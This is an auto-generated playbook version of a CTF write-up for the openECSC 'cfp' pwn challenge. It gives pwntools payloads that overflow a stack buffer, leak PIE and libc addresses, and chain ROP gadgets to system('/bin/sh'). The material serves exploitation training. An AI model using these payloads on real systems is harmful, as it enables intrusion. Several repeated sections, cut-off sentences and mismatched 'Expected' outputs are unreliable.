# cfp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9B2F07A0C8F96113`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/openecsc/pwn/cfp/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/pwn/cfp/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge exploits a classic buffer overflow vulnerability combined with function pointer hijacking. The program reads 256 bytes into a 100-byte buffer, allowing us to overwrite a function pointer stored on the stack. With PIE and NX enabled, the solution requires a three-stage attack: (1) leak the PIE base by overflowing without null terminators to leak the function pointer address, (2) build a ROP chain to call puts(puts_got) to leak libc addresses and return to main, (3) call user_func() to exit the loop cleanly and execute a final ROP chain that calls system("/bin/sh"). The challenge title hints at the vulnerability—C's function pointers become dangerous when stack-based and user-controlled.

## Concept

Reproduce the documented solution for cfp and recover the flag.

## Objective

Reproduce the documented solution for cfp and recover the flag.

## Prerequisites

- Binary Ninja for reverse engineering pwntools for exploit development Docker for local testing Python 3

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 6/6 snippets parsed; none executed.

## Indicators

- Initial Analysis
- main()` (decompiled):
- admin_func()`:
- user_func()`:

## Tools

python, pwntools, checksec, docker

## Phases

### analysis: Initial Analysis

Running checksec on the binary: Key observations: No stack canary → Buffer overflows are possible NX enabled → Can't execute shellcode on the stack PIE enabled → Need to leak addresses first

Documented artifact:
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        PIE enabled

### analysis: `main()` (decompiled):

Perform the documented `main()` (decompiled): step.

```c
puts("Hello functional world! Whats your name?");
fgets(&buf, 0x100, stdin);  // Reads 256 bytes!

if (strncmp(&buf, "admin", 5) != 0)
    var_10_1 = user_func;
else
    var_10_1 = admin_func;

do {
    i = var_10_1(&buf);  // Calls function pointer!
} while (i != 0);

puts("bye!");
return 0;
```

### analysis: `admin_func()`:

Perform the documented `admin_func()`: step.

```c
printf("hello %s!\n", arg1);
puts("bossman, you get an extra loop!");
return 1;  // Non-zero keeps the loop going
```

### analysis: `user_func()`:

Aha! The vulnerability: buf is defined as char buf[0x64] (100 bytes) fgets() reads 0x100 (256 bytes) Classic buffer overflow: 156 bytes overflow!

```c
printf("hello %s.\n", arg1);
puts("you're just a regular user.");
return 0;  // Zero exits the loop
```

### analysis: Finding the Stack Layout

Looking at the disassembly, I traced where everything lives: Stack layout: [rbp-0x70] → Buffer start (112 bytes from rbp) [rbp-0x8] → Function pointer (8 bytes from rbp) [rbp] → Saved RBP [rbp+0x8] → Return address Offset calculation: Buffer to function pointer: 0x70 - 0x8 = 0x68 = 104 bytes Buffer to saved RBP: 0x70 = 112 bytes Buffer to return address: 0x70 + 0x8 = 120 bytes Key insight: By overflowing 104 bytes, I can overwrite the function pointer. By overflowing 120+ bytes, I can control th

```asm
lea     rax, [rbp-0x70]    ; buf starts here
mov     qword [rbp-0x8], rax ; function pointer here
```

**Expected:** return address: 0x70 + 0x8 = 120 bytes Key insight: By overflowing 104 bytes, I can overwrite the function pointer.

### analysis: Stage 1: Leaking PIE Base

Problem: With PIE enabled, I don't know where admin_func, user_func, or any gadgets are located. Solution: Leak the function pointer itself! Here's the trick: When admin_func() does printf("hello %s!\n", arg1), the %s format specifier prints the buffer as a C string until it hits a null byte. If I send 104 bytes without a null terminator, the %s will continue reading past the buffer and print the function pointer value stored at [rbp-0x8]! Payload 1: Result: The leaked bytes \xa9\x11\x00\x00\x00

```python
payload = b"admin" + b"B" * 99  # 104 bytes, no null
```

**Expected:** hello adminBBBBB...BBBB\xa9\x11\x00\x00\x00\x00!

### analysis: Stage 1: Leaking PIE Base (command 2)

Problem: With PIE enabled, I don't know where admin_func, user_func, or any gadgets are located. Solution: Leak the function pointer itself! Here's the trick: When admin_func() does printf("hello %s!\n", arg1), the %s format specifier prints the buffer as a C string until it hits a null byte. If I send 104 bytes without a null terminator, the %s will continue reading past the buffer and print the function pointer value stored at [rbp-0x8]! Payload 1: Result: The leaked bytes \xa9\x11\x00\x00\x00

```python
leaked_bytes = leaked_line[104:110]  # Extract 6 bytes
leaked_addr = u64(leaked_bytes + b'\x00\x00')  # Pad to 8 bytes
pie_base = leaked_addr - 0x11a9  # admin_func offset
```

**Expected:** hello adminBBBBB...BBBB\xa9\x11\x00\x00\x00\x00!

### analysis: Stage 2: Leaking libc

Problem: I need system() to get a shell, but it's in libc. With ASLR, libc's base address is randomized. Solution: Leak a libc address from the GOT (Global Offset Table). The GOT contains pointers to libc functions after they've been resolved. If I can read the GOT entry for puts, I can calculate libc's base address. But how do I read the GOT? Remember: I can control the return address! When admin_func() returns, I can make it return to a ROP chain instead of back to main's loop. ROP Chain Plan:

Documented artifact:
pop rdi              ; Set up argument
   ; Argument: address of puts in GOT  
puts@plt             ; Call puts(puts_got) to print the address
main                 ; Return to main for another round

**Expected:** bye!
\x20\xf4\x7d\xb7\xc3\x7f   ← This is puts@libc!
Hello functional world! Whats your name?

### analysis: Stage 2: Leaking libc (command 2)

Problem: I need system() to get a shell, but it's in libc. With ASLR, libc's base address is randomized. Solution: Leak a libc address from the GOT (Global Offset Table). The GOT contains pointers to libc functions after they've been resolved. If I can read the GOT entry for puts, I can calculate libc's base address. But how do I read the GOT? Remember: I can control the return address! When admin_func() returns, I can make it return to a ROP chain instead of back to main's loop. ROP Chain Plan:

```python
payload = b"A" * 104           # Fill buffer
payload += p64(admin_func)     # Function pointer (returns 1)
payload += b"B" * 8            # Saved RBP (doesn't matter)
payload += p64(pop_rdi)        # Start of ROP chain
payload += p64(puts_got)       # Argument
payload += p64(puts_plt)       # Call puts
payload += p64(main)           # Loop back to main
```

**Expected:** bye!
\x20\xf4\x7d\xb7\xc3\x7f   ← This is puts@libc!
Hello functional world! Whats your name?

### analysis: Stage 2: Leaking libc (command 3)

Problem: I need system() to get a shell, but it's in libc. With ASLR, libc's base address is randomized. Solution: Leak a libc address from the GOT (Global Offset Table). The GOT contains pointers to libc functions after they've been resolved. If I can read the GOT entry for puts, I can calculate libc's base address. But how do I read the GOT? Remember: I can control the return address! When admin_func() returns, I can make it return to a ROP chain instead of back to main's loop. ROP Chain Plan:

```python
puts_libc = u64(leaked_bytes.ljust(8, b'\x00'))
libc_base = puts_libc - 0x84420  # puts offset in libc
system_addr = libc_base + 0x52290
binsh_addr = libc_base + 0x1b45bd
```

**Expected:** bye!
\x20\xf4\x7d\xb7\xc3\x7f   ← This is puts@libc!
Hello functional world! Whats your name?

### exploitation: Stage 3: Popping a Shell

Final objective: Call system("/bin/sh") to get a shell. The setup: I'm back at the "Whats your name?" prompt (third iteration) I know PIE base → I know all gadget addresses I know libc base → I know system() and /bin/sh addresses I can overflow again The plan: 1. Overflow the buffer 2. Set function pointer to user_func (returns 0, exits loop) 3. Place ROP chain at return address: system("/bin/sh") 4. When user_func returns 0, the loop exits, main does puts("bye!"), then returns, executing our RO

```python
payload = b"A" * 104
payload += p64(user_func)      # Returns 0, exits loop
payload += p64(0)              # Saved RBP
payload += p64(pop_rdi)        # Set rdi = "/bin/sh"
payload += p64(binsh_addr)
payload += p64(ret_gadget)     # Stack alignment!
payload += p64(system_addr)    # Call system
```

**Expected:** returns 0, exits loop) 3.

### flag_recovery: Getting the Flag

Once I had the shell: 🎉 FLAG CAPTURED!

```bash
cat /flag.txt
```

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/openecsc/pwn/cfp/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/pwn/cfp/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
